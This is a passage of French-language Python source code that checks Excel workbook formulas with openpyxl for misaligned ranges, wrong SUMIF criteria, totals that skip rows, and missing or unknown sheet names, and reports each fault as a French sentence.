    valeur d'erreur, mais le dernier mois est faux. Une plage qui s'arrête au
    milieu de la série (un mois voulu) n'est pas visée.
    """
    if not _A_CRITERES.search(formule):
        return None
    for cite, nu, col1, debut, col2, fin in _PLAGE_D_UNE_COLONNE.findall(_code(formule)):
        if col1.upper() != col2.upper():
            continue
        nom = cite.replace("''", "'") if cite else nu
        if nom and nom not in classeur.sheetnames:
            continue
        cible = classeur[nom] if nom else feuille
        colonne = column_index_from_string(col1.upper())
        haut, bas = sorted((int(debut), int(fin)))
        if bas - haut < 2 or bas + 1 > cible.max_row:
            continue

        def valeur(ligne: int, cible: Any = cible, colonne: int = colonne) -> Any:
            return cible.cell(row=ligne, column=colonne).value if ligne >= 1 else None

        if (
            _saisi_en_serie(valeur(haut)) and not _saisi_en_serie(valeur(haut - 1))
            and _saisi_en_serie(valeur(bas)) and _saisi_en_serie(valeur(bas + 1))
            and not _saisi_en_serie(valeur(bas + 2))
        ):
            lettre = col1.upper()
            ou = f"'{nom}'!" if nom else ""
            return (
                f"laisse {ou}{lettre}{bas + 1}, la dernière ligne de la série qu'elle lit "
                f"({ou}{lettre}{haut}:{lettre}{bas}) : le calcul ignore cette ligne. "
                f"Étends chaque plage de la formule jusqu'à la ligne {bas + 1}."
            )
    return None


def verifier_classeur(chemin: Path | str | Any, *, limite: int = 2000) -> list[str]:
    """Erreurs du classeur, en français, une par formule fautive. Un chemin, ou un classeur déjà ouvert.

    Liste vide : rien de faux n'a été trouvé (une formule que l'évaluateur
    ne sait pas calculer n'est jamais déclarée fausse).
    """
    from app.services.skills.quantites_ecrites import ce_qui_ne_se_calcule_pas

    classeur = load_workbook(str(chemin)) if isinstance(chemin, (str, Path)) else chemin
    erreurs: list[str] = []
    evaluateur = _Evaluateur(classeur)
    try:
        noms_definis = {nom.upper() for nom in classeur.defined_names}
    except Exception:  # noqa: BLE001
        noms_definis = set()
    vues = 0
    for feuille in classeur.worksheets:
        colonnes_ht: dict[int, int] = {}
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                valeur = cellule.value
                if cellule.data_type != "f":
                    if isinstance(valeur, str) and (entete := _MONTANT_FACTURE.fullmatch(valeur)):
                        if entete[1].casefold() == "ht":
                            colonnes_ht[cellule.column] = cellule.row
                            continue
                    if not _nombre_ou_formule(valeur):
                        colonnes_ht.pop(cellule.column, None)
                    continue
                if not (isinstance(valeur, str) and valeur.startswith("=") and len(valeur) > 1):
                    continue
                vues += 1
                if vues > limite:
                    return erreurs
                adresse = f"{feuille.title}!{cellule.coordinate}"
                if cellule.column in colonnes_ht:
                    diagnostic = _source_ht_invalide(feuille, cellule, valeur, colonnes_ht[cellule.column])
                    if diagnostic:
                        erreurs.append(
                            f"{adresse} {valeur} {diagnostic} au lieu d’un montant HT. "
                            "Renseigne le montant HT de la ligne à partir des données fournies."
                        )
                        continue
                statiques = _erreurs_statiques(valeur, noms_definis)
                if statiques:
                    erreurs.append(f"{adresse} {valeur} : " + " ; ".join(statiques))
                    continue
                if decalage := plage_decalee(feuille, valeur):
                    erreurs.append(f"{adresse} {valeur} {decalage}")
                    continue
                if glissee := plage_glissee(classeur, feuille, valeur):
                    erreurs.append(f"{adresse} {valeur} {glissee}")
                    continue
                if tronquee := plage_tronquee(classeur, feuille, valeur):
                    erreurs.append(f"{adresse} {valeur} {tronquee}")
                    continue
                if en_texte := ce_qui_ne_se_calcule_pas(classeur, feuille, valeur):
                    erreurs.append(f"{adresse} {valeur} {en_texte}")
                    continue
                try:
                    evaluateur.cellule(feuille, cellule.row, cellule.column)
                except _ErreurExcel as erreur:
                    explication = _EXPLICATIONS.get(erreur.code, "")
                    code = "référence circulaire" if erreur.code == "circulaire" else erreur.code
                    erreurs.append(
                        f"{adresse} {valeur} donne {code}"
                        + (f" ({explication})" if explication and erreur.code != "circulaire" else "")
                    )
                except _NonEvaluable:
                    continue
                except Exception as erreur:  # noqa: BLE001 - jamais bloquant
                    logger.debug("Évaluation impossible de %s : %s", adresse, erreur)
    try:
        erreurs.extend(sommes_hors_de_leur_colonne(classeur, corriger=False))
    except Exception as erreur:  # noqa: BLE001 - un filet ne casse jamais la création
        logger.debug("Contrôle des sommes rangées impossible : %s", erreur)
    try:
        erreurs.extend(incoherences_des_totaux(classeur, evaluateur))
    except Exception as erreur:  # noqa: BLE001 - un filet ne casse jamais la création
        logger.debug("Contrôle des totaux impossible : %s", erreur)
    if erreurs:
        try:
            erreurs = _dire_l_onglet_manquant(classeur, erreurs)
        except Exception as erreur:  # noqa: BLE001 - la phrase ne casse jamais le refus
            logger.debug("Diagnostic d'onglet impossible : %s", erreur)
    erreurs.extend(phrases_d_onglet_manquant(totaux_sans_onglet(classeur)))
    try:
        erreurs = _dire_les_onglets_inconnus(classeur.sheetnames, erreurs)
    except Exception as erreur:  # noqa: BLE001 - la phrase ne casse jamais le refus
        logger.debug("Diagnostic d'onglet inconnu impossible : %s", erreur)
    return erreurs


_REFERENCE_D_ONGLET = re.compile(r"(?:'((?:[^']|'')+)'|([^\W\d][\w.]*))!")


def _dire_les_onglets_inconnus(onglets: list[str], erreurs: list[str]) -> list[str]:
    """0.92 (N-03) : une formule vers un onglet qui n'existe pas.

    Le générateur nomme chaque onglet d'après le titre de son tableau ; le
    modèle, qui ne voit pas ces noms, en devinait d'autres et lisait trente
    fois « donne #REF! (référence hors du classeur) ». Ces erreurs laissent
    la place à une phrase qui cite les onglets visés et les onglets présents.
    """
    presents = set(onglets)
    inconnus: list[str] = []
    gardees: list[str] = []
    exemple = ""
    for erreur in erreurs:
        formule = erreur.partition(" ")[2]
        vises = [
            (cite.replace("''", "'") if cite else nu)
            for cite, nu in _REFERENCE_D_ONGLET.findall(formule.partition(" donne ")[0])
        ]
        absents = [nom for nom in vises if nom not in presents]
        if erreur.endswith("donne #REF! (référence hors du classeur)") and absents:
            exemple = exemple or erreur.removesuffix(" donne #REF! (référence hors du classeur)")
            inconnus.extend(nom for nom in absents if nom not in inconnus)
            continue
        gardees.append(erreur)
    if not inconnus:
        return erreurs
    cites = ", ".join(f"« {nom} »" for nom in inconnus[:5])
    if len(inconnus) > 5:
        cites += f" et {len(inconnus) - 5} autre(s)"
    liste = ", ".join(f"« {nom} »" for nom in onglets[:40])
    phrase = (
        f"Des formules visent des onglets qui n'existent pas dans ce classeur : {cites} (par exemple {exemple}). "
        f"Les onglets du classeur sont : {liste}. Écris les formules avec ces noms exacts, entre "
        "apostrophes s'ils contiennent une espace (depuis un tableau Markdown, chaque onglet prend le titre "
        "« ## » qui précède son tableau)."
    )
    return [phrase, *gardees]


def _dire_l_onglet_manquant(classeur: Any, erreurs: list[str]) -> list[str]:
    """Remplace les erreurs dues à un nom d'onglet manquant par une phrase.

    Camille (cinquième vague) lisait « Total par collaborateur!B4
    =SUMIF(…) donne référence circulaire ; … et 4 autre(s) » et le modèle,
    qui relit ce refus, refaisait la même faute. Les erreurs des formules
    fautives, et les références circulaires de leur onglet qui en
    découlent, laissent la place à une phrase par onglet : ce qui est faux
    en mots du métier, puis le détail et le geste.
    """
    manquants = onglets_manquants(classeur)
    touchees = {
        m.feuille for m in manquants if any(e.startswith(f"{m.feuille}!{m.cellule} ") for e in erreurs)
    }
    if not touchees:
        return erreurs
    retenus = [m for m in manquants if m.feuille in touchees]
    adresses = {f"{m.feuille}!{m.cellule} " for m in retenus}
    reste = [
        e
        for e in erreurs
        if not any(e.startswith(a) for a in adresses)
        and not (
            e.endswith("donne référence circulaire")
            and any(e.startswith(f"{feuille}!") for feuille in touchees)
        )
    ]
    return phrases_d_onglet_manquant(retenus) + reste


# =SUMIF(plage, critère[, somme]) et ses cousines à un seul critère, seules
# dans leur cellule : la forme des blocs « total par collaborateur ».
_PAR_CRITERE = re.compile(
    r"^=\s*(SUMIF|COUNTIF|AVERAGEIF)\(\s*(\$?[A-Z]{1,3}\$?\d+:\$?[A-Z]{1,3}\$?\d+)\s*,"
    r"\s*(?:(\$?[A-Z]{1,3})(\$?)(\d+)|\"([^\"]+)\")\s*(?:,\s*(\$?[A-Z]{1,3}\$?\d+:\$?[A-Z]{1,3}\$?\d+)\s*)?\)$",
    re.IGNORECASE,
)
_SOMME_SIMPLE = re.compile(r"^=\s*SUM\(\s*(\$?[A-Z]{1,3}\$?\d+:\$?[A-Z]{1,3}\$?\d+)\s*\)$", re.IGNORECASE)
_LIBELLE_DE_TOTAL = re.compile(r"^\s*(sous[- ]?)?total\b", re.IGNORECASE)


def _cle_de_texte(valeur: Any) -> str | None:
    if valeur is None or isinstance(valeur, bool):
        return None
    texte = str(valeur).strip()
    if not texte or texte.startswith("="):
        return None
    return texte.casefold()


def _ligne_de_total(feuille: Any, ligne: int) -> bool:
    return any(
        isinstance(cellule.value, str) and _LIBELLE_DE_TOTAL.match(cellule.value)
        for cellule in feuille[ligne]
    )


def incoherences_des_totaux(classeur: Any, evaluateur: Any | None = None) -> list[str]:
    """Totaux par critère qui ne lisent pas leur ligne, ou qui ne retombent
    pas sur le total général. Une phrase par défaut, lisible par l'utilisateur.

    Camille, 08/12 : la ligne « Camille Roux » additionnait les dépenses de
    Léa Fontaine (critère `B12` au lieu de `B11`), Karim lisait la ligne
    « Total général » et valait 0, et rien ne le signalait. Deux contrôles,
    bornés aux formules simples (`=SUMIF(plage,cellule,somme)` seule dans sa
    cellule, critère sur la même feuille, ligne non bloquée par un `$`) :

    1. le critère lit une ligne de total, ou une autre ligne que la sienne
       alors que sa propre ligne porte, dans la même colonne, une autre
       valeur de la plage de critères ;
    2. quand un bloc a autant de totaux par critère que la plage a de
       valeurs distinctes, leur somme égale, à l'arrondi près, le `=SUM` de
       la même colonne qui couvre la plage sommée (ou le bloc lui-même).
    """
    evaluateur = evaluateur or _Evaluateur(classeur)
    erreurs: list[str] = []
    signalees: set[tuple[str, int]] = set()  # une phrase par ligne, pas par colonne
    for feuille in classeur.worksheets:
        groupes: dict[tuple[int, str, str], list[tuple[int, Any]]] = {}
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                valeur = cellule.value
                if cellule.data_type != "f" or not isinstance(valeur, str):
                    continue
                trouve = _PAR_CRITERE.match(valeur.replace(" ", ""))
                if not trouve:
                    continue
                fonction, plage, col_crit, ligne_bloquee, ligne_crit, texte, somme = trouve.groups()
                if ligne_bloquee:
                    continue
                c1, l1, c2, l2 = range_boundaries(plage.replace("$", ""))
                if c1 is None or l1 is None or c2 is None or l2 is None:
                    continue
                if (c2 - c1 + 1) * (l2 - l1 + 1) > 5000:
                    continue
                connues = {
                    cle
                    for lig in range(l1, l2 + 1)
                    for col in range(c1, c2 + 1)
                    if (cle := _cle_de_texte(feuille.cell(row=lig, column=col).value))
                }
                if texte is not None:  # critère écrit en texte : seul le contrôle 2
                    if fonction.upper() == "SUMIF" and l1 <= cellule.row <= l2:
                        continue
                    if fonction.upper() == "SUMIF":
                        groupes.setdefault(
                            (cellule.column, plage.replace("$", "").upper(),
                             (somme or plage).replace("$", "").upper()), []
                        ).append((cellule.row, len(connues)))
                    continue
                colonne_crit = column_index_from_string(col_crit.replace("$", "").upper())
                ligne_lue = int(ligne_crit)
                adresse = f"{feuille.title}!{cellule.coordinate}"
                lue = feuille.cell(row=ligne_lue, column=colonne_crit).value
                propre = _cle_de_texte(feuille.cell(row=cellule.row, column=colonne_crit).value)
                if ligne_lue != cellule.row and l1 <= cellule.row <= l2:
                    continue  # formule posée dans les données : autre usage
                if ligne_lue != cellule.row and propre in connues and propre != _cle_de_texte(lue):
                    libelle = feuille.cell(row=cellule.row, column=colonne_crit).value
                    if (feuille.title, cellule.row) not in signalees:
                        signalees.add((feuille.title, cellule.row))
                        erreurs.append(
                            f"{adresse} {valeur} : le total de « {libelle} » lit la ligne "
                            f"{ligne_lue} ("
                            + (f"« {lue} »" if _cle_de_texte(lue) else "une cellule vide")
                            + "), il ne compte donc pas ses propres montants"
                        )
                    continue
                if ligne_lue != cellule.row and _ligne_de_total(feuille, ligne_lue):
                    if (feuille.title, cellule.row) not in signalees:
                        signalees.add((feuille.title, cellule.row))
                        erreurs.append(
                            f"{adresse} {valeur} : le critère est lu sur une ligne de total "
                            f"(ligne {ligne_lue}), ce total ne compte rien de juste"
                        )
                    continue
                if fonction.upper() == "SUMIF":
                    cle_somme = (somme or plage).replace("$", "").upper()
                    groupes.setdefault(
                        (cellule.column, plage.replace("$", "").upper(), cle_somme), []
                    ).append((cellule.row, len(connues)))
        erreurs.extend(_totaux_de_bloc_decales(feuille, evaluateur, signalees))
        erreurs.extend(_ecart_au_total_general(feuille, groupes, evaluateur, signalees))
    return erreurs


def _nombre_ou_formule(valeur: Any) -> bool:
    if isinstance(valeur, bool) or valeur is None:
        return False
    if isinstance(valeur, (int, float)):
        return True
    return isinstance(valeur, str) and valeur.startswith("=") and len(valeur) > 1


def _titres_en_annees(feuille: Any, ligne: int) -> bool:
    """« Mois | 2025 | 2026 » : des titres de colonnes. Le total de deux années était refusé, « oublie la ligne Mois » (0.94)."""
    valeurs = [c.value for c in feuille[ligne] if c.value not in (None, "")]
    annees = [v for v in valeurs if isinstance(v, int) and not isinstance(v, bool) and 1990 <= v <= 2100]
    return bool(annees) and len(annees) < len(valeurs) and all(
        v in annees or (isinstance(v, str) and not v.startswith("=")) for v in valeurs) and (
        len(annees) > 1 or not isinstance(feuille.cell(row=max(1, ligne - 1), column=1).value, str))


def bloc_au_dessus(feuille: Any, ligne_total: int, colonne_index: int) -> tuple[int, int] | None:
    """Lignes (première, dernière) du bloc chiffré collé au-dessus d'un total.

    Le bloc est la suite de cellules qui portent un nombre ou une formule,
    dans la colonne du total, de la ligne juste au-dessus vers le haut ; il
    s'arrête sur un texte, une cellule vide ou une autre ligne de total.
    """
    fin = ligne_total - 1
    debut = fin + 1
    ligne = fin
    while ligne >= 1:
        if _ligne_de_total(feuille, ligne) or _titres_en_annees(feuille, ligne):
            break
        if not _nombre_ou_formule(feuille.cell(row=ligne, column=colonne_index).value):
            break
        debut = ligne
        ligne -= 1
    if fin - debut + 1 < 2:
        return None
    return debut, fin


def _totaux_de_bloc_decales(
    feuille: Any, evaluateur: Any, signalees: set[tuple[str, int]]
) -> list[str]:
    """Un total de bloc dont la plage ne couvre pas les lignes du bloc.

    Camille, 08/12 (Synthetic) : sous les quatre lignes « Total par
    collaborateur » (14 à 17), « TOTAL » valait `=SUM(B13:B16)` : l'en-tête
    au lieu de Karim, 229,50 au lieu de 327,50, annoncé « créé ». Le contrôle
    des groupes ne le voyait pas, faute d'un `=SUM` dont la plage couvre
    exactement le bloc. Borné à un `=SUM(Xa:Xb)` d'une seule colonne, la
    sienne, sans nom d'onglet, sur une ligne de total, collé sous un bloc
    d'au moins deux lignes chiffrées : refusé quand la plage chevauche le
    bloc mais en oublie une ligne, et que soit la plage part de la ligne de
    texte du dessus (l'en-tête), soit le total recalculé n'est plus la somme
    du bloc.
    """
    erreurs: list[str] = []
    for ligne_cellules in feuille.iter_rows():
        for cellule in ligne_cellules:
            valeur = cellule.value
            if cellule.data_type != "f" or not isinstance(valeur, str):
                continue
            trouve = _SOMME_SIMPLE.match(valeur.replace(" ", ""))
            if not trouve or "!" in valeur:
                continue
            c1, l1, c2, l2 = range_boundaries(trouve.group(1).replace("$", ""))
            if c1 is None or l1 is None or c2 is None or l2 is None:
                continue
            if c1 != c2 or c1 != cellule.column or l2 >= cellule.row:
                continue
            if not _ligne_de_total(feuille, cellule.row):
                continue
            bloc = bloc_au_dessus(feuille, cellule.row, cellule.column)
            if bloc is None:
                continue
            debut, fin = bloc
            if l2 < debut or l1 > fin or (l1 <= debut and l2 >= fin):
                continue  # autre plage (total général), ou le bloc entier
            oubliees = [lig for lig in range(debut, fin + 1) if not l1 <= lig <= l2]
            lues = [
                (haut, bas)
                for lig in range(max(l1, debut), min(l2, fin) + 1)
                if isinstance(formule := feuille.cell(row=lig, column=cellule.column).value, str) and formule.startswith("=")
                for nom, g, haut, dr, bas in references_de(formule, feuille.title)
                if nom == feuille.title and g <= cellule.column <= dr
            ]
            if all(any(haut <= lig <= bas for haut, bas in lues) for lig in oubliees):
                continue  # 0.94 : « Net HT + TVA » après une remise : le net l'a déjà comptée, rien n'est oublié.
            prend_le_texte = l1 == debut - 1 and not _nombre_ou_formule(
                feuille.cell(row=l1, column=cellule.column).value
            )
            try:
                total = _nombre(evaluateur.cellule(feuille, cellule.row, cellule.column))
                attendu = sum(
                    _nombre(evaluateur.cellule(feuille, lig, cellule.column))
                    for lig in range(debut, fin + 1)
                )
            except Exception:  # noqa: BLE001 - non évaluable : on ne conclut pas
                continue
            ecart = abs(total - attendu) > 0.01 + 1e-9 * abs(attendu)
            if not (prend_le_texte or ecart):
                continue
            cle = (feuille.title, cellule.row)
            if cle in signalees:
                continue
            signalees.add(cle)
            premiere = oubliees[0]
            libelle = _libelle_de_ligne(feuille, premiere)
            phrase = (
                f"{feuille.title}!{cellule.coordinate} {valeur} : ce total additionne les "
                f"lignes {l1} à {l2} alors que le bloc qu'il totalise va de la ligne "
                f"{debut} à la ligne {fin}"
            )
            if prend_le_texte:
                phrase += f" ; il prend la ligne d'en-tête {l1}"
            phrase += (
                f" et oublie la ligne {premiere}"
                + (f" (« {libelle} »)" if libelle else "")
                + (f" et {len(oubliees) - 1} autre(s)" if len(oubliees) > 1 else "")
            )
            if ecart:
                phrase += f" : il fait {_montant(total)} au lieu de {_montant(attendu)}"
            erreurs.append(phrase)
    return erreurs


def _libelle_de_ligne(feuille: Any, ligne: int) -> str:
    for colonne_index in range(1, min(feuille.max_column, 6) + 1):
        valeur = feuille.cell(row=ligne, column=colonne_index).value
        if isinstance(valeur, str) and valeur.strip() and not valeur.startswith("="):
            return valeur.strip()
    return ""


def _ecart_au_total_general(
    feuille: Any,
    groupes: dict[tuple[int, str, str], list[tuple[int, Any]]],
    evaluateur: Any,
    signalees: set[tuple[str, int]] | None = None,
) -> list[str]:
    """Totaux par groupe comparés au total général de ce qu'ils répartissent.

    Deux références, chacune seulement si le classeur la porte : le `=SUM`
    collé sous le bloc dans sa colonne (le total du bloc), et le `=SUM` de
    la feuille dont la plage est exactement la plage sommée par les SUMIF
    (le total général, souvent dans une autre colonne : Camille, 08/12, bloc
    « Total HT » en B, total général HT en D10). Le total du bloc doit
    retomber sur le total général ; à défaut de total général, sur la
    somme de ses lignes.
    """
    signalees = signalees if signalees is not None else set()
    erreurs: list[str] = []
    for (colonne, _plage, somme), membres in groupes.items():
        distinctes = membres[0][1]
        lignes = sorted(ligne for ligne, _ in membres)
        if len(lignes) < 2 or len(lignes) != distinctes:
            continue
        s1, s_l1, s2, s_l2 = range_boundaries(somme)
        lettre_col = get_column_letter(colonne)
        plage_sommee = f"{get_column_letter(s1)}{s_l1}:{get_column_letter(s2)}{s_l2}"
        bloc = f"{lettre_col}{lignes[0]}:{lettre_col}{lignes[-1]}"
        try:
            parts = sum(_nombre(evaluateur.cellule(feuille, lig, colonne)) for lig in lignes)
        except Exception:  # noqa: BLE001 - non évaluable : on ne conclut pas
            continue

        general: Any = None
        total_du_bloc: Any = None
        for ligne in range(lignes[-1] + 1, min(lignes[-1] + 6, feuille.max_row) + 1):
            cellule = feuille.cell(row=ligne, column=colonne)
            if cellule.data_type != "f" or not isinstance(cellule.value, str):
                continue
            trouve = _SOMME_SIMPLE.match(cellule.value.replace(" ", ""))
            if not trouve or "!" in cellule.value:
                continue
            lue = trouve.group(1).replace("$", "").upper()
            if lue == plage_sommee:
                general = cellule
                break
            c1, l1, c2, l2 = range_boundaries(lue)
            if (
                c1 == c2 == colonne
                and l1 is not None
                and l2 is not None
                and l2 >= lignes[0] - 1
                and l1 <= lignes[-1]
            ):
                total_du_bloc = cellule
                break
        if general is None and s1 == s2:
            general = _somme_de_la_plage(feuille, plage_sommee, s1)

        try:
            valeur_generale = (
                _nombre(evaluateur.cellule(feuille, general.row, general.column))
                if general is not None
                else None
            )
            valeur_du_bloc = (
                _nombre(evaluateur.cellule(feuille, total_du_bloc.row, total_du_bloc.column))
                if total_du_bloc is not None
                else None
            )
        except Exception:  # noqa: BLE001
            continue

        def _differe(a: float, b: float) -> bool:
            return abs(a - b) > 0.01 + 1e-9 * abs(b)

        if valeur_generale is not None and _differe(parts, valeur_generale):
            erreurs.append(
                f"{feuille.title}!{bloc} : les totaux par groupe font {_montant(parts)} "
                f"mais le total général {feuille.title}!{general.coordinate} fait "
                f"{_montant(valeur_generale)}"
            )
            continue
        if total_du_bloc is None or valeur_du_bloc is None:
            continue
        reference = valeur_generale if valeur_generale is not None else parts
        if not _differe(valeur_du_bloc, reference):
            continue
        cle = (feuille.title, total_du_bloc.row)
        if cle in signalees:
            continue
        signalees.add(cle)
        quoi = (
            f"le total général {feuille.title}!{general.coordinate}"
            if general is not None
            else "la somme des lignes du bloc"
        )
        erreurs.append(
            f"{feuille.title}!{total_du_bloc.coordinate} {total_du_bloc.value} : le total "
            f"du bloc {bloc} fait {_montant(valeur_du_bloc)}, mais {quoi} fait "
            f"{_montant(reference)}"
        )
    return erreurs


def _somme_de_la_plage(feuille: Any, plage: str, colonne_index: int) -> Any:
    """La cellule `=SUM(plage)` de la feuille, dans la colonne de la plage."""
    for ligne_cellules in feuille.iter_rows(min_col=colonne_index, max_col=colonne_index):
        for cellule in ligne_cellules:
            if cellule.data_type != "f" or not isinstance(cellule.value, str):
                continue
            trouve = _SOMME_SIMPLE.match(cellule.value.replace(" ", ""))
            if trouve and "!" not in cellule.value and (
                trouve.group(1).replace("$", "").upper() == plage
            ):
                return cellule
    return None


def _montant(valeur: float) -> str:
    return f"{valeur:,.2f}".replace(",", " ").replace(".", ",")


def references_de(formule: str, feuille_courante: str) -> list[tuple[str, int, int, int, int]]:
    """Plages lues par une formule : (feuille, col_min, lig_min, col_max, lig_max)."""
    plages: list[tuple[str, int, int, int, int]] = []
    try:
        jetons = Tokenizer(formule).items
    except Exception:  # noqa: BLE001
        return plages
    for jeton in jetons:
        if jeton.type != Token.OPERAND or jeton.subtype != Token.RANGE:
            continue
        texte = jeton.value
        feuille = feuille_courante
        if "!" in texte:
            feuille, _, texte = texte.rpartition("!")
            if feuille.startswith("'") and feuille.endswith("'"):
                feuille = feuille[1:-1].replace("''", "'")
        try:
            col_min, lig_min, col_max, lig_max = range_boundaries(texte.replace("$", ""))
        except (ValueError, TypeError):
            continue
        if None in (col_min, lig_min, col_max, lig_max):
            continue
        plages.append((feuille, col_min, lig_min, col_max, lig_max))
    return plages


# --------------------------------------------------------------------------
# Plages sans nom d'onglet qui visent le tableau d'un autre onglet
# --------------------------------------------------------------------------
# Camille, cinquième vague (Synthetic) : les totaux par collaborateur posés
# sur un onglet « Total par collaborateur » écrivaient
# `=SUMIF($B$4:$B$9,"Camille Roux",$D$4:$D$9)` sans nom d'onglet. Lue sur
# son propre onglet, la plage se contient elle-même : référence circulaire,
# classeur refusé deux fois, et le modèle ne savait pas que c'était le nom
# d'onglet qui manquait.


def _plages_sans_onglet(formule: str) -> list[tuple[int, int, int, int]]:
    """Plages de plusieurs cellules écrites sans nom d'onglet."""
    plages: list[tuple[int, int, int, int]] = []
    try:
        jetons = Tokenizer(formule).items
    except Exception:  # noqa: BLE001
        return plages
    for jeton in jetons:
        if jeton.type != Token.OPERAND or jeton.subtype != Token.RANGE:
            continue
        if "!" in jeton.value or ":" not in jeton.value:
            continue
        try:
            c1, l1, c2, l2 = range_boundaries(jeton.value.replace("$", ""))
        except (ValueError, TypeError):
            continue
        if None in (c1, l1, c2, l2):
            continue
        plages.append((int(c1), int(l1), int(c2), int(l2)))
    return plages


def _vide(valeur: Any) -> bool:
    return valeur is None or (isinstance(valeur, str) and not valeur.strip())


def bloc_exact(feuille: Any, c1: int, l1: int, c2: int, l2: int) -> bool:
    """La plage couvre exactement les lignes de données d'un tableau.

    Au-dessus, une ligne d'en-tête (un texte dans chaque colonne de la
    plage) ; dedans, aucune ligne vide ni ligne de total ; dessous, rien
    dans ces colonnes, ou une ligne de total.
    """
    if l1 < 2 or l2 < l1:
        return False
    for col in range(c1, c2 + 1):
        entete = feuille.cell(row=l1 - 1, column=col).value
        if not isinstance(entete, str) or _vide(entete) or entete.startswith("="):
            return False
    for lig in range(l1, l2 + 1):
        if _ligne_de_total(feuille, lig):
            return False
        if all(_vide(feuille.cell(row=lig, column=col).value) for col in range(c1, c2 + 1)):
            return False
    dessous = l2 + 1
    return _ligne_de_total(feuille, dessous) or all(
        _vide(feuille.cell(row=dessous, column=col).value) for col in range(c1, c2 + 1)
    )


@dataclass
class OngletManquant:
    """Une formule dont une référence sans nom d'onglet vise un autre onglet."""

    feuille: str
    cellule: str
    formule: str
    plages: list[tuple[int, int, int, int]]
    candidats: list[str]


_ADRESSE_SIMPLE = r"\$?[A-Z]{1,3}\$?[1-9]\d{0,6}"
_REFERENCE_DIRECTE = re.compile(rf"^=\s*({_ADRESSE_SIMPLE})\s*$", re.IGNORECASE)
_REFERENCE_DE_MONTANT_HT = re.compile(
    rf"=\s*(?P<gauche>1(?:\.0+)?\s*\*\s*)?(?P<adresse>{_ADRESSE_SIMPLE})"
    r"(?:\s*\*\s*(?P<droite>1(?:\.0+)?))?\s*",
    re.IGNORECASE,
)
ENTETES_LIBELLE_FACTURE = {"description", "description mission", "désignation", "libellé", "mission", "prestation"}
_MONTANT_FACTURE = re.compile(
    r"\s*(?:(?:total|montant)\s+)?(HT|TVA|TTC)"
    r"(?:\s*\(?\s*(\d+(?:[.,]\d+)?)\s*%\s*\)?)?(?:\s*(?:\(\s*€\s*\)|€))?\s*",
    re.IGNORECASE,
)


def libelle_montant_facture(valeur: Any) -> re.Match[str] | None:
    """Reconnaît les libellés de montants HT, TVA et TTC et leur taux éventuel."""
    return _MONTANT_FACTURE.fullmatch(valeur) if isinstance(valeur, str) else None


def _entete_du_total(feuille: Any, ligne: int, colonne: int) -> str:
    """En-tête de la colonne si la cellule totalise le tableau juste au-dessus."""
    if ligne > feuille.max_row or colonne > feuille.max_column:
        return ""
    valeur = feuille.cell(row=ligne, column=colonne).value
    somme = _SOMME_SIMPLE.fullmatch(valeur) if isinstance(valeur, str) else None
    if somme is None or not _ligne_de_total(feuille, ligne):
        return ""
    c1, l1, c2, l2 = range_boundaries(somme[1].replace("$", ""))
    if c1 != colonne or c2 != colonne or l2 != ligne - 1 or l1 is None or l1 < 2 or l1 > l2:
        return ""
    entete = feuille.cell(row=l1 - 1, column=colonne).value
    return entete if isinstance(entete, str) else ""


def _libelle_du_recapitulatif(valeur: Any) -> re.Match[str] | None:
    if isinstance(valeur, str) and _LIBELLE_DE_TOTAL.match(valeur):
        return libelle_montant_facture(valeur)
    return None


def totaux_sans_onglet(classeur: Any) -> list[OngletManquant]:
    """Repère les liens de facturation qui lisent une cellule locale vide.

    Un autre onglet est candidat quand la même adresse contient le total
    de la colonne correspondant au libellé HT, TVA ou TTC du récapitulatif.
    Les libellés peuvent être à gauche ou groupés au-dessus des formules.
    Une cellule locale remplie, y compris d'un zéro, garde la priorité.
    """
    feuilles = classeur.worksheets
    if len(feuilles) < 2:
        return []
    manquants = []
    for feuille in feuilles:
        entetes: list[re.Match[str] | None] = []
        for ligne in feuille.iter_rows():
            entetes_precedentes = entetes
            entetes = [_libelle_du_recapitulatif(cellule.value) for cellule in ligne]
            libelle_a_gauche = entetes[0] if entetes else None
            horizontal = sum(libelle is not None for libelle in entetes_precedentes) >= 2
            for position, cellule in enumerate(ligne):
                if cellule.data_type != "f" or not isinstance(cellule.value, str):
                    continue
                attendu = libelle_a_gauche if position else None
                if attendu is None and horizontal:
                    attendu = entetes_precedentes[position]
                if attendu is None:
                    continue
                reference = _REFERENCE_DIRECTE.fullmatch(cellule.value)
                if reference is None:
                    continue
                c1, l1, c2, l2 = range_boundaries(reference[1].replace("$", ""))
                if c1 is None or l1 is None or c2 is None or l2 is None:
                    continue
                if l1 <= feuille.max_row and c1 <= feuille.max_column and not _vide(
                    feuille.cell(row=l1, column=c1).value
                ):
                    continue
                candidats = []
                for autre in feuilles:
                    if autre is feuille:
                        continue
                    nature = libelle_montant_facture(_entete_du_total(autre, l1, c1))
                    if nature is None or nature[1].casefold() != attendu[1].casefold():
                        continue
                    if nature[2] and attendu[2] and nature[2].replace(",", ".") != attendu[2].replace(",", "."):
                        continue
                    candidats.append(autre.title)
                if candidats:
                    manquants.append(
                        OngletManquant(feuille.title, cellule.coordinate, cellule.value, [(c1, l1, c2, l2)], candidats)
                    )
    return manquants


def onglets_manquants(classeur: Any) -> list[OngletManquant]:
    """Formules fausses parce qu'il leur manque le nom de l'onglet des données.

    Une formule est retenue quand une de ses plages sans nom d'onglet, lue
    sur son propre onglet, est vide ou la contient elle-même (ou contient
    une formule déjà retenue, sans être un tableau exact de son onglet) ;
    ses candidats sont les autres onglets où TOUTES ses plages sans nom
    retombent exactement sur les lignes de données d'un tableau.
    """
    retenues: dict[tuple[str, int, int], OngletManquant] = {}
    formules: list[tuple[Any, Any, list[tuple[int, int, int, int]]]] = []
    for feuille in classeur.worksheets:
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                valeur = cellule.value
                if not (isinstance(valeur, str) and valeur.startswith("=") and cellule.data_type == "f"):
                    continue
                plages = _plages_sans_onglet(valeur)
                if plages and all((c2 - c1 + 1) * (l2 - l1 + 1) <= 5000 for c1, l1, c2, l2 in plages):
                    formules.append((feuille, cellule, plages))
    if len(classeur.worksheets) < 2:
        return []

    def candidats(feuille: Any, plages: list[tuple[int, int, int, int]]) -> list[str]:
        return [
            autre.title
            for autre in classeur.worksheets
            if autre.title != feuille.title
            and all(bloc_exact(autre, *plage) for plage in plages)
        ]

    change = True
    while change:
        change = False
        for feuille, cellule, plages in formules:
            cle = (feuille.title, cellule.row, cellule.column)
            if cle in retenues:
                continue
            fautive = False
            for c1, l1, c2, l2 in plages:
